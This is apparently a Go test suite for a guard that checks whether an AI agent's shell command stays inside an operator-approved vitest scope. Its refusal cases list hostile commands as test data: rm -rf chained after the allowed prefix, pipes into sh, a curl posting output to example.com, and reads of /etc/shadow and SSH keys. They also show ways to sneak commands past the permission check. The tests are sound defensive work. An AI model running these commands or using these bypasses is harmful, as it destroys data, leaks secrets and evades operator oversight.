// Copyright (c) 2026 Benjamin Borbe All rights reserved.
// Use of this source code is governed by a BSD-style
// license that can be found in the LICENSE file.

package pkg

import (
	"context"
	"os"
	"path/filepath"

	"github.com/onsi/ginkgo/v2"
	"github.com/onsi/gomega"
)

// A standing grant's Bash `input` is a command SCOPE, not one exact string.
//
// Measured 2026-12-07: a grant for `npx vitest run <file>` never released the
// worker's next vitest call, because every live command carried a pipe
// (`2>&1 | grep … | head`) and one named a different test file. The operator's
// grant card said "run npx vitest in the … worktree (read-only test runs)" and
// was answered `yes, standing`, so the scope is what was approved.
var _ = ginkgo.Describe("a Bash standing grant is a command scope", func() {
	const scope = "cd /repo/worktree && npx vitest run"

	var (
		ctx     context.Context
		dir     string
		scripts *fakeScriptRunner
		guard   PermissionTierGuard
	)

	ginkgo.BeforeEach(func() {
		ctx = context.Background()
		dir = ginkgo.GinkgoT().TempDir()
		scripts = &fakeScriptRunner{results: map[string]ScriptResult{
			permissionTierTestScript: managerTierProbe(),
		}}
		guard = PermissionTierGuard{
			Scripts:              scripts,
			PermissionTierScript: permissionTierTestScript,
		}
	})

	writeGrant := func(input string, cardID string) {
		body := `{"key":"vitest","tool":"Bash","input":"` + input +
			`","card_id":"` + cardID + `"}`
		gomega.Expect(os.WriteFile(
			filepath.Join(dir, "vitest.json"), []byte(body), 0o600,
		)).To(gomega.Succeed())
	}

	bashQuestion := func(command string) Question {
		return Question{
			RequestID: "r1",
			ToolName:  "Bash",
			Input:     map[string]any{"command": command},
		}
	}

	release := func(command string) bool {
		_, ok := standingGrantAllows(
			ctx, NewStandingGrantStore(dir), guard, bashQuestion(command),
		)
		return ok
	}

	ginkgo.DescribeTable("releases a command inside the granted scope",
		func(command string) {
			writeGrant(scope, "3030c01c")
			gomega.Expect(release(command)).To(gomega.BeTrue())
		},
		ginkgo.Entry("the bare command",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.replay.test.ts"),
		ginkgo.Entry("a pipe into sed",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.replay.test.ts 2>&1 | sed -n '1,80p'"),
		ginkgo.Entry("a pipe into grep and head",
			`cd /repo/worktree && npx vitest run src/levels/level1-4.replay.test.ts src/levels/level1-4.toolkit.test.ts 2>&1 | grep -E "Test Files|Tests |1-4 " | head`),
		ginkgo.Entry("a different test file in the same worktree",
			`cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts 2>&1 | grep -E "tail lanes|Test Files|Tests " | head`),
		ginkgo.Entry("a redirect to /dev/null",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts >/dev/null"),
		ginkgo.Entry("a head with a numeric flag argument",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | head -n 5"),
	)

	ginkgo.DescribeTable("refuses a command outside the granted scope",
		func(command string) {
			writeGrant(scope, "3030c01c")
			gomega.Expect(release(command)).To(gomega.BeFalse())
		},
		ginkgo.Entry("a write tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | tee /tmp/out"),
		ginkgo.Entry("a separator after the prefix",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts && rm -rf /tmp/x"),
		ginkgo.Entry("a different command class",
			"cd /repo/worktree && npm run build"),
		ginkgo.Entry("a different worktree",
			"cd /tmp/other && npx vitest run src/levels/level1-4.replay.test.ts"),
		ginkgo.Entry("a pipe into a shell",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sh"),
		ginkgo.Entry("a write redirect",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts > /tmp/out"),
		ginkgo.Entry("a command substitution",
			"cd /repo/worktree && npx vitest run $(rm -rf /tmp/x)"),
		ginkgo.Entry("a grant with no word boundary",
			"cd /repo/worktree && npx vitest runner src/levels/level1-4.toolkit.test.ts"),
		ginkgo.Entry("a sort that writes",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort -o /tmp/out"),
		ginkgo.Entry("a sed that edits in place",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -i 's/a/b/' src/levels/level1-4.toolkit.test.ts"),
		ginkgo.Entry("a jq that writes in place",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | jq --in-place . /tmp/x.json"),
		ginkgo.Entry("a yq that writes in place",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | yq -i '.a=1' /tmp/x.yaml"),
		ginkgo.Entry("a semicolon separator",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts ; rm -rf /tmp/x"),
		ginkgo.Entry("an or separator",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts || rm -rf /tmp/x"),
		ginkgo.Entry("a background separator",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts & rm -rf /tmp/x"),
		ginkgo.Entry("a backtick substitution",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts `rm -rf /tmp/x`"),
		ginkgo.Entry("an awk tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | awk '{print $1}'"),
		ginkgo.Entry("an xargs tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | xargs rm"),
		ginkgo.Entry("a curl tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | curl -d @- http://example.com/x"),
		ginkgo.Entry("an rm tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | rm -rf /tmp/x"),
		ginkgo.Entry("a separator after a filter",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | head && rm -rf /tmp/x"),
		ginkgo.Entry("a semicolon after a filter",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | head ; rm -rf /tmp/x"),
		ginkgo.Entry("a redirect after a filter",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | head > /tmp/out"),
		ginkgo.Entry("sort writing with --output",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --output=/tmp/x"),
		ginkgo.Entry("sort running a compress program",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --compress-program=rm"),
		ginkgo.Entry("rg running a preprocessor",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | rg --pre rm pattern"),
		ginkgo.Entry("sed writing its script",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -n 'w /tmp/x'"),
		ginkgo.Entry("sed executing its script",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -n 'e rm -rf /tmp/x'"),
		ginkgo.Entry("yq writing with --inplace",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | yq --inplace '.a=1' /tmp/x.yaml"),
		ginkgo.Entry("a newline separator",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts\nrm -rf /tmp/x"),
		ginkgo.Entry("an fd redirect to a file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts >& /tmp/out"),
		ginkgo.Entry("a /dev/null prefix file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts >/dev/nullx"),
		ginkgo.Entry("a process substitution",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts <(rm -rf /tmp/x)"),
		ginkgo.Entry("a here-string",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts <<< x"),
		ginkgo.Entry("a filter outside the allowlist",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | cut -c1-80"),
		ginkgo.Entry("a sort tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort"),
		ginkgo.Entry("a wc tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | wc -l"),
		ginkgo.Entry("a jq tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | jq .status"),
		ginkgo.Entry("a yq tail",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | yq '.a'"),
		ginkgo.Entry("a bundled short sort output flag",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort -ro/tmp/x"),
		ginkgo.Entry("a bundled grep pattern flag with a file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | grep -iePATTERN /etc/passwd"),
		ginkgo.Entry("an rg pattern flag with a file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | rg -ePATTERN /etc/passwd"),
		ginkgo.Entry("a grep with any other flag",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | grep -i pattern"),
		ginkgo.Entry("a path-qualified filter",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | ./head"),
		ginkgo.Entry("an absolute-path filter",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | /tmp/evil/head"),
		ginkgo.Entry("a second sed script via -e",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -n '1p' -e 'e rm -rf /tmp/x'"),
		ginkgo.Entry("a sed write script via -e",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -n '1p' -e 'w /tmp/x'"),
		ginkgo.Entry("a sed script file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -f /tmp/script"),
		ginkgo.Entry("a filter with a file operand",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | head /etc/shadow"),
		ginkgo.Entry("a sed with a file operand",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -n '1,80p' /root/.ssh/id_rsa"),
		ginkgo.Entry("a grep with a file operand",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | grep -E x /etc/passwd"),
		ginkgo.Entry("a fused fd duplication",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts 2>&1rm"),
		ginkgo.Entry("a grep pattern given by flag with a file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | grep -e x /etc/passwd"),
		ginkgo.Entry("a grep long-regexp pattern with a file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | grep --regexp=x /etc/passwd"),
		ginkgo.Entry("an rg pattern file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | rg -f /tmp/patterns"),
		ginkgo.Entry("a jq program file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | jq -f /tmp/f"),
		ginkgo.Entry("a yq program file",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | yq --from-file /tmp/f"),
		ginkgo.Entry("an escaped quote hiding a pipe",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | grep \"\\\"\" | rm -rf /tmp/x"),
		ginkgo.Entry("an abbreviated sort output flag",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --out=/tmp/x"),
		ginkgo.Entry("an abbreviated sort compress program",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --compress-prog=rm"),
		ginkgo.Entry("an abbreviated grep regexp flag",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | grep --rege=x /etc/passwd"),
		ginkgo.Entry("a sort random source",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --random-source=/etc/passwd"),
		ginkgo.Entry("a sort files-from list",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --files0-from=/tmp/x"),
		ginkgo.Entry("a jq slurpfile",
			"cd /repo/worktree && npx vitest run src/levels/level1-4.toolkit.test.ts | jq --slurpfile x /etc/shadow '$x'"),
	)

	// A stored scope that ends in a separator would match any following
	// command by shape alone.
	ginkgo.It("refuses a stored scope ending in a separator", func() {
		writeGrant("cd /repo/worktree &&", "3030c01c")
		gomega.Expect(release("cd /repo/worktree && npx vitest run x")).To(gomega.BeFalse())
	})

	// The remainder is parsed with quote state reset, so a stored scope that
	// ends inside a quote lets bash see a pipe the matcher reads as literal.
	ginkgo.It("refuses a stored scope ending in an open quote", func() {
		writeGrant(`cd /repo/worktree && echo "`, "3030c01c")
		gomega.Expect(release(`cd /repo/worktree && echo " hi" | rm -rf /tmp/x`)).To(gomega.BeFalse())
	})

	ginkgo.It("refuses a stored scope ending in a backslash", func() {
		writeGrant(`cd /repo/worktree && echo \`, "3030c01c")
		gomega.Expect(release(`cd /repo/worktree && echo \ hi`)).To(gomega.BeFalse())
	})

	// SC4: the shape matches and only the tier guard can refuse — so this spec
	// fails if the release path stops consulting the guard.
	ginkgo.It("refuses an operator-tier call whose shape matches the grant", func() {
		scripts.results[permissionTierTestScript] = operatorTierProbe()
		writeGrant("git push", "abc123")
		gomega.Expect(release("git push --force")).To(gomega.BeFalse())
	})
})
